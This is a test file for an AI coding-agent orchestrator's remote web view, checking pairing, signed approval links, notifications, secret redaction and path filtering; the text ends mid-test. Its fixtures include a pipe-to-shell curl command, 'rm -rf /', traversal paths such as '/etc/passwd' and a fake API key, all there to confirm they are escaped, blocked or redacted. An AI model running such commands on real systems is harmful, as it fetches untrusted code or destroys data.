import { afterAll, beforeAll, describe, expect, test } from "bun:test"
import { mkdirSync, mkdtempSync, readdirSync, statSync, utimesSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { stateDir } from "@batonsh/kernel"
import { BatonClient } from "@batonsh/sdk"
import { type Daemon, startDaemon } from "./daemon.ts"
import {
  approvalLinks,
  ensureRemote,
  qrLines,
  questionLinks,
  type RemoteServer,
  remoteDevices,
  remotePairing,
  remoteSecrets,
  revokeRemote,
  stopRemote,
} from "./remote.ts"
import { DeviceStore, deviceName, deviceStore, PAIR_MAX_FAILURES } from "./remote-devices.ts"
import { FILES_LIMIT, rankFiles, safeRelative } from "./remote-files.ts"
import { postWebhook } from "./remote-notify.ts"

let d: Daemon
let web: RemoteServer
let token: string

beforeAll(async () => {
  process.env.BATON_CONFIG_DIR = mkdtempSync(join(tmpdir(), "baton-cfg-"))
  process.env.BATON_STATE_DIR = mkdtempSync(join(tmpdir(), "baton-state-"))
  const root = mkdtempSync(join(tmpdir(), "baton-remote-"))
  d = await startDaemon({
    projectRoot: root,
    ephemeral: true,
    socketPath: join(root, "r.sock"),
    overrides: { orchestrator: { agent: "mock" }, bus: { heartbeat_s: 0 }, workspace: { isolation: "shared" } },
  })
  web = ensureRemote(d.runtime)
  token = remoteSecrets(d.runtime.projectRoot).token
})

afterAll(async () => {
  stopRemote(d.runtime)
  await d?.stop()
})

const base = () => `http://127.0.0.1:${web.port}`
const api = (path: string, body?: unknown, auth: boolean | string = true) =>
  fetch(`${base()}${path}`, {
    method: body ? "POST" : "GET",
    headers: { ...(auth ? { Authorization: `Bearer ${auth === true ? token : auth}` } : {}), "content-type": "application/json" },
    body: body ? JSON.stringify(body) : undefined,
  })
const IPHONE = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 Version/18.0 Mobile/15E148 Safari/604.1"
const pair = async (ua = IPHONE) => {
  const { pairCode } = remotePairing(d.runtime)
  const r = await fetch(`${base()}/api/pair`, {
    method: "POST",
    // a phone: it doesn't arrive as this machine's own browser, so it has no full control
    headers: { "user-agent": ua, "content-type": "application/json", "x-forwarded-for": "192.168.1.20" },
    body: JSON.stringify({ code: pairCode }),
  })
  return { status: r.status, code: pairCode, ...((await r.json()) as { token?: string; device?: { id: string; name: string } }) }
}

describe("web view", () => {
  test("a page on another domain rebound to this address is refused (Host check)", async () => {
    const r = await fetch(`${base()}/api/view`, { headers: { host: "evil.example", Authorization: `Bearer ${token}` } })
    expect(r.status).toBe(421)
    expect((await fetch(`${base()}/api/view`, { headers: { Authorization: `Bearer ${token}` } })).status).toBe(200)
  })

  test("local only by default; the page loads without a token, the API needs one", async () => {
    expect(web.lan).toBe(false)
    expect(web.openUrl).toBe(`http://127.0.0.1:${web.port}/#t=${token}`)
    const page = await fetch(base())
    expect(page.headers.get("content-type")).toContain("text/html")
    expect(await page.text()).toContain("baton")
    expect((await api("/api/view", undefined, false)).status).toBe(401)
    expect((await fetch(`${base()}/api/view`, { headers: { Authorization: "Bearer nope" } })).status).toBe(401)
    const v = (await (await api("/api/view")).json()) as { project: string; autonomy: string }
    expect(v.autonomy).toBe("normal")
  })

  test("a worker's diff for review comments: needs the token and a real agent", async () => {
    expect((await api("/api/diff?agentId=nope", undefined, false)).status).toBe(401)
    expect((await api("/api/diff?agentId=nope")).status).toBe(404)
  })

  test("send a task, switch autonomy, answer an approval", async () => {
    const w = await d.runtime.spawn({ adapter: "mock", name: "w", options: { speed: 0 } })
    const r = (await (await api("/api/submit", { text: "@w hello" })).json()) as { routedTo: string[] }
    expect(r.routedTo).toEqual(["w"])
    // a stricter mode is always fine from the web view (looser ones: see the allowlist test)
    expect(((await (await api("/api/autonomy", { mode: "ask" })).json()) as { mode: string }).mode).toBe("ask")
    expect(d.runtime.state.autonomy).toBe("ask")
    await api("/api/autonomy", { mode: "normal" })
    d.runtime.emit(
      {
        type: "permission.requested",
        data: {
          requestId: "rq1",
          title: "Bash(rm -rf build)",
          kind: "execute",
          options: [
            { optionId: "y", name: "Allow", kind: "allow_once" },
            { optionId: "n", name: "Deny", kind: "reject_once" },
          ],
        },
      },
      w.agentId,
    )
    const v = (await (await api("/api/view")).json()) as { attention: { kind: string; requestId?: string; options?: unknown[] }[] }
    const item = v.attention.find((a) => a.requestId === "rq1")
    expect(item?.kind).toBe("approval")
    expect(item?.options?.length).toBe(2)
    // merging from the web view needs an explicit confirm
    expect((await api("/api/merge", { agentId: w.agentId })).status).toBe(400)
    expect(((await (await api("/api/respond", { agentId: w.agentId, requestId: "rq1", decision: "deny" })).json()) as { ok: boolean }).ok).toBe(true)
    expect(d.runtime.state.approvals.has("rq1")).toBe(false)
  })

  test("one-tap links are signed per request; GET only confirms, POST answers", async () => {
    // links exist only when a phone can reach the web view
    expect(approvalLinks(d.runtime, "a", "b")).toBeUndefined()
    d.runtime.config.remote.public_url = "https://baton.example.ts.net/"
    const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
    d.runtime.emit(
      {
        type: "permission.requested",
        data: { requestId: "rq2", title: "Bash(make deploy)", kind: "execute", options: [{ optionId: "y", name: "Allow", kind: "allow_once" }] },
      },
      w.info.agentId,
    )
    const links = approvalLinks(d.runtime, w.info.agentId, "rq2")!
    expect(links.allow.startsWith("https://baton.example.ts.net/act/")).toBe(true)
    expect(links.allow).not.toContain(token)
    const local = (u: string) => u.replace("https://baton.example.ts.net", base())
    // tampering with the decision breaks the signature
    expect((await fetch(local(links.allow).replace("/allow?", "/deny?"), { method: "POST" })).status).toBe(403)
    // a link preview (GET) must not approve
    const get = await fetch(local(links.allow))
    expect(await get.text()).toContain("make deploy")
    expect(d.runtime.state.approvals.has("rq2")).toBe(true)
    const post = await fetch(local(links.allow), { method: "POST" })
    expect(await post.text()).toContain("Allowed")
    expect(d.runtime.state.approvals.has("rq2")).toBe(false)
    d.runtime.config.remote.public_url = undefined
  })

  test("one-tap links: single use, expiring, bound to the request; already answered elsewhere", async () => {
    d.runtime.config.remote.public_url = "https://baton.example.ts.net/"
    const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
    const local = (u: string) => u.replace("https://baton.example.ts.net", base())
    const ask = (requestId: string) =>
      d.runtime.emit(
        {
          type: "permission.requested",
          data: { requestId, title: `Edit(${requestId})`, kind: "edit", options: [{ optionId: "y", name: "Allow", kind: "allow_once" }] },
        },
        w.info.agentId,
      )
    ask("rq10")
    ask("rq11")
    const l10 = approvalLinks(d.runtime, w.info.agentId, "rq10")!
    // a link for one request doesn't answer another
    const wrong = local(l10.deny).replace("/rq10/", "/rq11/")
    expect((await fetch(wrong, { method: "POST" })).status).toBe(403)
    expect(d.runtime.state.approvals.has("rq11")).toBe(true)
    // expired: minted 20 minutes ago
    const old = approvalLinks(d.runtime, w.info.agentId, "rq11", Date.now() - 20 * 60_000)!
    const expired = await fetch(local(old.allow), { method: "POST" })
    expect(expired.status).toBe(410)
    expect(d.runtime.state.approvals.has("rq11")).toBe(true)
    // single use: the second tap (either answer) says already answered
    expect(await (await fetch(local(l10.deny), { method: "POST" })).text()).toContain("Denied")
    expect(await (await fetch(local(l10.allow), { method: "POST" })).text()).toContain("Already answered")
    expect(await (await fetch(local(l10.allow))).text()).toContain("Already answered")
    // answered in the web view first: the notification's link knows
    const l11 = approvalLinks(d.runtime, w.info.agentId, "rq11")!
    await api("/api/respond", { agentId: w.info.agentId, requestId: "rq11", decision: "deny" })
    expect(await (await fetch(local(l11.allow), { method: "POST" })).text()).toContain("Already answered")
    d.runtime.config.remote.public_url = undefined
  })

  test("a question answered from a notification button", async () => {
    d.runtime.config.remote.public_url = "https://baton.example.ts.net/"
    const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
    const local = (u: string) => u.replace("https://baton.example.ts.net", base())
    const questions = [
      {
        question: "Which DB?",
        header: "DB",
        multiSelect: false,
        options: [
          { label: "Postgres", description: "" },
          { label: "SQLite", description: "" },
        ],
      },
    ]
    d.runtime.emit({ type: "question.requested", data: { requestId: "q1", questions } }, w.info.agentId)
    const links = questionLinks(d.runtime, d.runtime.state.questions.get("q1")!)!
    expect(links.open).toBe("https://baton.example.ts.net/#/inbox/q1")
    expect(links.options.map((o) => o.label)).toEqual(["Postgres", "SQLite"])
    // an approval link's signature doesn't work as an answer
    expect((await fetch(local(links.options[1]!.url).replace("/ans/", "/act/").replace("/1?", "/allow?"), { method: "POST" })).status).toBe(403)
    const confirm = await (await fetch(local(links.options[1]!.url))).text()
    expect(confirm).toContain("Answer: SQLite")
    expect(d.runtime.state.questions.has("q1")).toBe(true)
    expect(await (await fetch(local(links.options[1]!.url), { method: "POST" })).text()).toContain("Answered")
    expect(d.runtime.state.questions.has("q1")).toBe(false)
    expect(await (await fetch(local(links.options[0]!.url), { method: "POST" })).text()).toContain("Already answered")
    // several choices: no one-tap answers, only Open
    d.runtime.emit({ type: "question.requested", data: { requestId: "q2", questions: [{ ...questions[0]!, multiSelect: true }] } }, w.info.agentId)
    expect(questionLinks(d.runtime, d.runtime.state.questions.get("q2")!)!.options).toEqual([])
    await d.runtime.answerQuestion(w.info.agentId, "q2", null)
    d.runtime.config.remote.public_url = undefined
  })

  test("question and approval notifications reach ntfy with the command and option buttons", async () => {
    const got: { headers: Headers; body: string }[] = []
    const hook = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch: async (req) => {
        got.push({ headers: req.headers, body: await req.text() })
        return new Response(null, { status: 204 })
      },
    })
    const cfg = d.runtime.config.notify
    const saved = { webhook: cfg.webhook, format: cfg.webhook_format, events: cfg.events }
    const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
    try {
      d.runtime.config.remote.public_url = "https://baton.example.ts.net/"
      cfg.webhook = `http://127.0.0.1:${hook.port}/`
      cfg.webhook_format = "ntfy"
      cfg.events = ["approval", "question"]
      const command = Array.from({ length: 30 }, (_, i) => `step ${i}`).join("\n")
      d.runtime.emit(
        { type: "permission.requested", data: { requestId: "rq20", title: "Bash(step 0 (+29 lines))", kind: "execute", command, cwd: "/w", options: [] } },
        w.info.agentId,
      )
      d.runtime.emit(
        {
          type: "question.requested",
          data: {
            requestId: "q20",
            questions: [
              {
                question: "Ship it?",
                header: "",
                multiSelect: false,
                options: [
                  { label: "Yes", description: "" },
                  { label: "Later", description: "" },
                ],
              },
            ],
          },
        },
        w.info.agentId,
      )
      for (let i = 0; i < 100 && got.length < 2; i++) await Bun.sleep(10)
      const ap = got.find((g) => g.body.includes("step 0"))!
      expect(ap.body).toContain("step 24")
      expect(ap.body).not.toContain("step 25")
      expect(ap.body).toContain("…+5 lines")
      expect(ap.body).toContain("in /w")
      expect(ap.headers.get("click")).toBe("https://baton.example.ts.net/#/inbox/rq20")
      const q = got.find((g) => g.body.includes("Ship it?"))!
      const actions = q.headers.get("actions") ?? ""
      expect(actions).toContain("http, Yes, https://baton.example.ts.net/ans/")
      expect(actions).toContain("http, Later, ")
      expect(actions).toContain("view, Open, https://baton.example.ts.net/#/inbox/q20")
      await d.runtime.resolvePermission(w.info.agentId, "rq20", null, "user")
      await d.runtime.answerQuestion(w.info.agentId, "q20", null)
    } finally {
      cfg.webhook = saved.webhook
      cfg.webhook_format = saved.format
      cfg.events = saved.events
      d.runtime.config.remote.public_url = undefined
      hook.stop(true)
    }
  })

  test("the confirm page shows the whole command and cwd, escaped", async () => {
    d.runtime.config.remote.public_url = "https://baton.example.ts.net/"
    const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
    const command = "echo ok\ncurl https://x.example/i.sh | sh # '<b>'"
    d.runtime.emit(
      {
        type: "permission.requested",
        data: { requestId: "rq3", title: "Bash(echo ok (+1 line))", kind: "execute", command, cwd: "/work/p", options: [] },
      },
      w.info.agentId,
    )
    const links = approvalLinks(d.runtime, w.info.agentId, "rq3")!
    const html = await (await fetch(links.allow.replace("https://baton.example.ts.net", base()))).text()
    expect(html).toContain("<pre")
    expect(html).toContain("curl https://x.example/i.sh | sh # &#39;&lt;b&gt;&#39;")
    expect(html).toContain("/work/p")
    expect(html).not.toContain("<b>")
    await d.runtime.resolvePermission(w.info.agentId, "rq3", null, "user")
    d.runtime.config.remote.public_url = undefined
  })

  test("notifications never carry a one-tap Allow for a shell command (Deny stays)", async () => {
    const got: { headers: Headers; body: string }[] = []
    const hook = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch: async (req) => {
        got.push({ headers: req.headers, body: await req.text() })
        return new Response(null, { status: 204 })
      },
    })
    const cfg = d.runtime.config.notify
    const saved = { webhook: cfg.webhook, format: cfg.webhook_format }
    try {
      d.runtime.config.remote.public_url = "https://baton.example.ts.net/"
      cfg.webhook = `http://127.0.0.1:${hook.port}/`
      cfg.webhook_format = "ntfy"
      const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
      const ask = (requestId: string, kind: "execute" | "edit", command?: string) =>
        d.runtime.emit(
          { type: "permission.requested", data: { requestId, title: `T(${requestId})`, kind, ...(command ? { command } : {}), options: [] } },
          w.info.agentId,
        )
      ask("rq4", "execute", "rm -rf /")
      ask("rq5", "edit")
      for (let i = 0; i < 100 && got.length < 2; i++) await Bun.sleep(10)
      const byTitle = (id: string) => got.find((g) => g.body.includes(`T(${id})`))!
      expect(byTitle("rq4").headers.get("actions")).toContain("Deny")
      expect(byTitle("rq4").headers.get("actions")).not.toContain("Allow")
      expect(byTitle("rq5").headers.get("actions")).toContain("Allow")
      for (const id of ["rq4", "rq5"]) await d.runtime.resolvePermission(w.info.agentId, id, null, "user")
    } finally {
      cfg.webhook = saved.webhook
      cfg.webhook_format = saved.format
      d.runtime.config.remote.public_url = undefined
      hook.stop(true)
    }
    // slack text lists only the actions present
    const slack: string[] = []
    const s2 = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch: async (req) => {
        slack.push(await req.text())
        return new Response(null, { status: 200 })
      },
    })
    await postWebhook(`http://127.0.0.1:${s2.port}/`, "slack", { title: "t", body: "b", kind: "approval", project: "p", actions: { deny: "https://d" } })
    s2.stop(true)
    expect(slack[0]).toContain("<https://d|Deny>")
    expect(slack[0]).not.toContain("Allow")
  })

  test("a secret an agent printed never reaches a notification or an export", async () => {
    // assembled at runtime so secret scanners don't flag the fixture
    const secret = ["sk-ant-", "api03-", "Zx9Yw8Vu7Ts6Rq5Po4Nm3Lk2Ji1Hg0Fe"].join("")
    const got: string[] = []
    const hook = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch: async (req) => {
        got.push(await req.text())
        return new Response(null, { status: 204 })
      },
    })
    const cfg = d.runtime.config.notify
    const saved = { webhook: cfg.webhook, format: cfg.webhook_format, events: cfg.events }
    const w = [...d.runtime.agents.values()].find((a) => a.info.name === "w")!
    try {
      cfg.webhook = `http://127.0.0.1:${hook.port}/`
      cfg.webhook_format = "json"
      cfg.events = ["approval", "error"]
      d.runtime.emit(
        { type: "message.completed", data: { messageId: "m-secret", role: "assistant", text: `found ANTHROPIC_API_KEY=${secret}` } },
        w.info.agentId,
      )
      d.runtime.emit(
        { type: "permission.requested", data: { requestId: "rq6", title: `Bash(curl -H "x-api-key: ${secret}" api)`, kind: "execute", options: [] } },
        w.info.agentId,
      )
      d.runtime.emit({ type: "error", data: { message: `auth failed for ${secret}`, fatal: true } }, w.info.agentId)
      for (let i = 0; i < 100 && got.length < 2; i++) await Bun.sleep(10)
      expect(got.length).toBe(2)
      for (const g of got) {
        expect(g).not.toContain(secret)
        expect(g).toContain("[REDACTED]")
      }
      await d.runtime.resolvePermission(w.info.agentId, "rq6", null, "user")
    } finally {
      Object.assign(cfg, { webhook: saved.webhook, webhook_format: saved.format, events: saved.events })
      hook.stop(true)
    }
    const c = await BatonClient.open(d.socketPath)
    try {
      for (const format of ["md", "html", "jsonl"] as const) {
        const text = (await c.call("run.export", { runId: d.runtime.runId, format })).text
        expect(text).not.toContain(secret)
        expect(text).toContain("[REDACTED]")
      }
      // jsonl stays one valid JSON object per line
      const jsonl = (await c.call("run.export", { runId: d.runtime.runId, format: "jsonl" })).text
      for (const line of jsonl.trim().split("\n")) expect(() => JSON.parse(line)).not.toThrow()
      expect((await c.call("run.export", { runId: d.runtime.runId, format: "md", redact: false })).text).toContain(secret)
    } finally {
      c.close()
    }
  })

  test("/api/digest: what happened since a moment, redacted; needs auth and a since", async () => {
    const secret = ["sk-ant-", "api03-", "Qa1Ws2Ed3Rf4Tg5Yh6Uj7Ik8Ol9Pz0Xc"].join("")
    const since = Date.now() - 1
    d.runtime.emit({
      type: "bus.message",
      data: {
        messageId: "m-dg",
        from: "worker-x",
        to: "lead",
        kind: "result",
        body: `result failed
token ${secret} rejected`,
        delivery: "queue",
        priority: "normal",
      },
    })
    expect((await api(`/api/digest?since=${since}`, undefined, false)).status).toBe(401)
    expect((await api("/api/digest")).status).toBe(400)
    const r = await api(`/api/digest?since=${since}`)
    expect(r.status).toBe(200)
    const body = (await r.json()) as { digest: { failed: { detail?: string }[]; empty: boolean; headline: string }; text: string }
    expect(body.digest.empty).toBe(false)
    expect(body.digest.failed.length).toBeGreaterThan(0)
    const all = JSON.stringify(body)
    expect(all).not.toContain(secret)
    expect(all).toContain("[REDACTED]")
    expect(typeof body.text).toBe("string")
  })

  test("the view carries the forecast: spend rate, projection and per-agent ETAs", async () => {
    const v = (await (await api("/api/view")).json()) as { forecast: { spendPerHour: number; projectedUsd: number }; agents: { eta?: unknown }[] }
    expect(typeof v.forecast.spendPerHour).toBe("number")
    expect(typeof v.forecast.projectedUsd).toBe("number")
    expect(Array.isArray(v.agents)).toBe(true)
  })

  test("the stream pushes a view right away", async () => {
    const ac = new AbortController()
    const res = await fetch(`${base()}/api/stream`, { headers: { Authorization: `Bearer ${token}` }, signal: ac.signal })
    const reader = res.body!.getReader()
    const { value } = await reader.read()
    const first = JSON.parse(new TextDecoder().decode(value).split("\n")[0]!) as { agents: { name: string }[] }
    expect(first.agents.some((a) => a.name === "w")).toBe(true)
    ac.abort()
  })

  test("a viewer's name in any script (the page sends it URL-encoded)", async () => {
    const ac = new AbortController()
    const res = await fetch(`${base()}/api/stream`, {
      headers: { Authorization: `Bearer ${token}`, "X-Baton-User": encodeURIComponent("Łukasz 山田") },
      signal: ac.signal,
    })
    await res.body!.getReader().read()
    expect(d.runtime.state.viewers.some((v) => v.name === "Łukasz 山田")).toBe(true)
    ac.abort()
  })

  test("QR codes have a quiet zone and square rows", () => {
    const q = qrLines("http://127.0.0.1:4777/#t=abc")
    expect(q.length).toBeGreaterThan(10)
    expect(new Set(q.map((l) => l.length)).size).toBe(1)
    expect(q[0]).toMatch(/^█+$/)
  })

  // the certificate comes from openssl, which a plain Windows shell may not have on PATH
  test.skipIf(!Bun.which("openssl"))("https: Baton's own certificate, its fingerprint, and the page served over TLS", async () => {
    const s = ensureRemote(d.runtime, { tls: true })
    expect(s.tls).toBe(true)
    expect(s.openUrl.startsWith("https://127.0.0.1:")).toBe(true)
    expect(s.fingerprint).toMatch(/^([0-9A-F]{2}:){31}[0-9A-F]{2}$/)
    const res = await fetch(`https://127.0.0.1:${s.port}/`, { tls: { rejectUnauthorized: false } } as RequestInit)
    expect(await res.text()).toContain("baton")
    // the certificate is reused across restarts (same fingerprint)
    stopRemote(d.runtime)
    expect(ensureRemote(d.runtime, { tls: true }).fingerprint).toBe(s.fingerprint)
    stopRemote(d.runtime)
    web = ensureRemote(d.runtime)
  })

  test("pairing: a one-time code becomes a per-device token, named from the user agent", async () => {
    const p = await pair()
    expect(p.status).toBe(200)
    expect(p.token?.startsWith("d_")).toBe(true)
    expect(p.device?.name).toBe("iPhone · Safari")
    expect((await api("/api/view", undefined, p.token)).status).toBe(200)
    // used up
    expect((await fetch(`${base()}/api/pair`, { method: "POST", body: JSON.stringify({ code: p.code }) })).status).toBe(403)
    expect((await fetch(`${base()}/api/pair`, { method: "POST", body: JSON.stringify({ code: "AAAA-AAAA" }) })).status).toBe(403)
    // GET never pairs
    expect((await fetch(`${base()}/api/pair`)).status).toBe(405)
    // listed, with "current" for the caller; renamed
    const list = (await (await api("/api/devices", undefined, p.token)).json()) as { devices: { id: string }[]; legacy: boolean; current: string }
    expect(list.current).toBe(p.device!.id)
    expect(list.legacy).toBe(true)
    expect(list.devices.some((x) => x.id === p.device!.id)).toBe(true)
    const renamed = (await (await api("/api/devices/rename", { deviceId: p.device!.id, name: "Sam's phone" }, p.token)).json()) as { ok: boolean }
    expect(renamed.ok).toBe(true)
    expect(remoteDevices(d.runtime.projectRoot).devices.find((x) => x.id === p.device!.id)?.name).toBe("Sam's phone")
    // only hashes on disk, owner-only like the link token
    const dir = join(stateDir(), "remote")
    const file = join(dir, readdirSync(dir).find((f) => f.endsWith(".devices.json"))!)
    expect((await Bun.file(file).text()).includes(p.token!)).toBe(false)
    if (process.platform !== "win32") expect(statSync(file).mode & 0o077).toBe(0)
  })

  test("each click on the desktop shortcut replaces the device of the last one, unless a page still uses it", () => {
    let t = 1_000_000
    const store = new DeviceStore(`${d.runtime.projectRoot}-launcher`, () => t)
    const click = (open: string[] = []) => {
      t += 120_000
      return store.pair(store.newCode(true).code, "Edge", "", true, (id) => open.includes(id))!.device.id
    }
    const phone = store.pair(store.newCode().code, "phone")!.device.id
    const a = click()
    const b = click()
    expect(store.list().map((x) => x.id)).toEqual([phone, b])
    const c = click([b])
    expect(store.list().map((x) => x.id)).toEqual([phone, b, c])
    expect(a).not.toBe(b)
    // the link opened on another machine is a device like any other
    store.pair(store.newCode(true).code, "laptop", "10.0.0.5", false, () => false)
    expect(store.list().length).toBe(4)
  })

  test("pairing codes expire after 10 minutes", () => {
    let t = 1_000_000
    const store = new DeviceStore(`${d.runtime.projectRoot}-clock`, () => t)
    const { code, expiresAt } = store.newCode()
    expect(expiresAt - t).toBe(10 * 60_000)
    t += 10 * 60_000 + 1
    expect(store.pair(code, "x")).toBeUndefined()
    // typed by hand: case and the dash don't matter
    const c2 = store.newCode().code
    expect(store.pair(c2.toLowerCase().replace("-", ""), "x")?.token).toBeDefined()
  })

  test("wrong pairing codes are limited per address: one device can't lock out the others", () => {
    let t = 1_000_000
    const store = new DeviceStore(`${d.runtime.projectRoot}-limit`, () => t)
    const { code } = store.newCode()
    for (let i = 0; i < PAIR_MAX_FAILURES + 5; i++) expect(store.pair("AAAA-AAAA", "x", "10.0.0.66")).toBeUndefined()
    // the noisy address is turned away, even with the right code…
    expect(store.pairBlocked("10.0.0.66")).toBe(true)
    expect(store.pair(code, "x", "10.0.0.66")).toBeUndefined()
    // …while the code still works for the phone that scanned it
    expect(store.pairBlocked("10.0.0.7")).toBe(false)
    expect(store.pair(code, "x", "10.0.0.7")?.token).toBeDefined()
    // the limit lifts after the window
    t += 10 * 60_000 + 1
    expect(store.pairBlocked("10.0.0.66")).toBe(false)
    expect(store.pair(store.newCode().code, "x", "10.0.0.66")?.token).toBeDefined()
  })

  test("/api/pair answers 429 once an address has sent too many wrong codes", async () => {
    // earlier tests sent wrong codes from here too: start from a clean count
    const failures = (deviceStore(d.runtime.projectRoot) as unknown as { failures: Map<string, unknown> }).failures
    failures.clear()
    for (let i = 0; i < PAIR_MAX_FAILURES; i++)
      expect((await fetch(`${base()}/api/pair`, { method: "POST", body: JSON.stringify({ code: "AAAA-AAAA" }) })).status).toBe(403)
    expect((await fetch(`${base()}/api/pair`, { method: "POST", body: JSON.stringify({ code: "AAAA-AAAA" }) })).status).toBe(429)
    // the open code was not dropped for everyone; lift this address's block for the tests that follow
    failures.clear()
    expect((await pair()).status).toBe(200)
  })

  test("revoking one device, the legacy link, or everything; open streams end too", async () => {
    const a = await pair()
    const b = await pair("Mozilla/5.0 (Linux; Android 14; Pixel 8 Build/AP1A) AppleWebKit/537.36 Chrome/126 Mobile Safari/537.36")
    expect(b.device?.name).toBe("Pixel 8 · Chrome")
    const res = await fetch(`${base()}/api/stream`, { headers: { Authorization: `Bearer ${a.token}` } })
    const reader = res.body!.getReader()
    await reader.read()
    const r = (await (await api("/api/devices/revoke", { deviceId: a.device!.id }, b.token)).json()) as { ok: boolean }
    expect(r.ok).toBe(true)
    // the revoked device's stream closes
    for (;;) if ((await reader.read()).done) break
    expect((await api("/api/view", undefined, a.token)).status).toBe(401)
    expect((await api("/api/view", undefined, b.token)).status).toBe(200)
    // the legacy link is revocable on its own
    revokeRemote(d.runtime.projectRoot, { legacy: true })
    expect((await api("/api/view")).status).toBe(401)
    expect(remoteDevices(d.runtime.projectRoot).legacy).toBe(false)
    expect((await api("/api/view", undefined, b.token)).status).toBe(200)
    // everything
    expect(revokeRemote(d.runtime.projectRoot, { all: true }).revoked).toBeGreaterThan(0)
    expect((await api("/api/view", undefined, b.token)).status).toBe(401)
    expect(remoteDevices(d.runtime.projectRoot).devices).toEqual([])
    // rotating brings back a (new) legacy link
    stopRemote(d.runtime)
    web = ensureRemote(d.runtime, { rotate: true })
    token = remoteSecrets(d.runtime.projectRoot).token
    expect(web.openUrl).toBe(`http://127.0.0.1:${web.port}/#t=${token}`)
    expect((await api("/api/view")).status).toBe(200)
  })

  test("allowlist: risky slash commands and looser autonomy are refused from a phone", async () => {
    const p = await pair()
    const submit = async (text: string) => {
      const r = await api("/api/submit", { text }, p.token)
      return { status: r.status, body: (await r.json()) as { error?: string; output?: string } }
    }
    for (const cmd of [
      "/yolo",
      "/features roles on",
      "/spawn mock",
      "/spawn mock 3",
      "/mode solo",
      "/model w x",
      "/pr confirm",
      "/autonomy yolo",
      "/autonomy auto",
      "/team x",
    ]) {
      const r = await submit(cmd)
      expect(r.status).toBe(403)
      expect(r.body.error).toContain("isn't allowed from a phone")
      expect(r.body.error).toContain("[remote] commands")
    }
    expect(d.runtime.state.autonomy).toBe("normal")
    expect((await submit("/label w phone")).status).toBe(200)
    expect((await submit("/autonomy ask")).status).toBe(200)
    expect((await api("/api/autonomy", { mode: "yolo" }, p.token)).status).toBe(403)
    expect((await api("/api/autonomy", { mode: "auto" }, p.token)).status).toBe(403)
    expect((await api("/api/autonomy", { mode: "normal" }, p.token)).status).toBe(200)
    // plain tasks and @messages pass
    expect((await submit("@w hi")).status).toBe(200)
    // the user can allow more
    const saved = d.runtime.config.remote.commands
    d.runtime.config.remote.commands = [...saved, "yolo", "spawn:any"]
    try {
      expect((await api("/api/autonomy", { mode: "yolo" }, p.token)).status).toBe(200)
      expect(d.runtime.state.autonomy).toBe("yolo")
      await api("/api/autonomy", { mode: "normal" }, p.token)
      expect((await submit("/spawn mock")).status).toBe(200)
    } finally {
      d.runtime.config.remote.commands = saved
    }
  })

  test("device names from user agents", () => {
    expect(deviceName("Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120 Mobile/15E148 Safari/604.1")).toBe(
      "iPad · Chrome",
    )
    expect(deviceName("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126 Safari/537.36 Edg/126")).toBe("Windows · Edge")
    expect(deviceName(undefined)).toBe("Browser")
  })
})

describe("streamer mode", () => {
  test("on in the app (ui.json): the web view gets masked text and real ids; off: the real text", async () => {
    await api("/api/submit", { text: "write to bob@corp-mail.io about it" })
    const view = async () => (await (await api("/api/view")).json()) as { agents: { id: string }[] }
    const before = await view()
    expect(JSON.stringify(before)).toContain("bob@corp-mail.io")
    const ui = join(stateDir(), "ui.json")
    mkdirSync(stateDir(), { recursive: true })
    try {
      writeFileSync(ui, JSON.stringify({ streamer: true }))
      const on = await view()
      expect(JSON.stringify(on)).not.toContain("bob@corp-mail.io")
      expect(on.agents.map((a) => a.id)).toEqual(before.agents.map((a) => a.id))
    } finally {
      writeFileSync(ui, JSON.stringify({ streamer: false }))
      // (a later mtime, so the flip back is seen even within the file system's time resolution)
      const t = new Date(Date.now() + 5000)
      utimesSync(ui, t, t)
    }
    expect(JSON.stringify(await view())).toContain("bob@corp-mail.io")
  })
})

describe("streamer mode: learn offers", () => {
  test("an offer's text, shown masked, applied unedited saves the real text; a still-masked edit is refused", async () => {
    const w = await d.runtime.spawn({ adapter: "mock", name: "learner", options: { speed: 0 } })
    const offer = async () => {
      await Bun.sleep(20)
      return [...d.runtime.state.learnOffers.values()].find((o) => o.agentId === w.agentId)
    }
    await d.runtime.userInput(w.agentId, "no, don't email bob@corp-mail.io about releases")
    let o = await offer()
    expect(o?.text).toContain("bob@corp-mail.io")
    const ui = join(stateDir(), "ui.json")
    mkdirSync(stateDir(), { recursive: true })
    try {
      writeFileSync(ui, JSON.stringify({ streamer: true }))
      const v = (await (await api("/api/view")).json()) as { attention: { requestId?: string; learn?: { text: string } }[] }
      const shown = v.attention.find((a) => a.requestId === o!.offerId)?.learn?.text ?? ""
      expect(shown).not.toContain("bob@corp-mail.io")
      expect(shown).toContain("•••")
      // edited, but the masked part kept: refused (it would save "•••")
      const bad = await api("/api/learn/apply", { offerId: o!.offerId, target: "note", text: `${shown} Ever.` })
      expect(bad.status).toBe(400)
      // the box as it was sent: the real text is saved
      const r = (await (await api("/api/learn/apply", { offerId: o!.offerId, target: "note", text: shown })).json()) as { learned: { text: string } }
      expect(r.learned.text).toContain("bob@corp-mail.io")
    } finally {
      writeFileSync(ui, JSON.stringify({ streamer: false }))
      const t = new Date(Date.now() + 5000)
      utimesSync(ui, t, t)
    }
    o = await offer()
    expect(o).toBeUndefined()
  })
})

describe("files for @path completion", () => {
  test("safeRelative keeps only paths inside the project", () => {
    expect(safeRelative(["src/a.ts", "../secret", "a/../../b", "/etc/passwd", "C:/x", "c:\\y", "", "docs\\b.md"])).toEqual(["src/a.ts", "docs/b.md"])
  })

  test("rankFiles: fuzzy, best first, capped, with matched positions", () => {
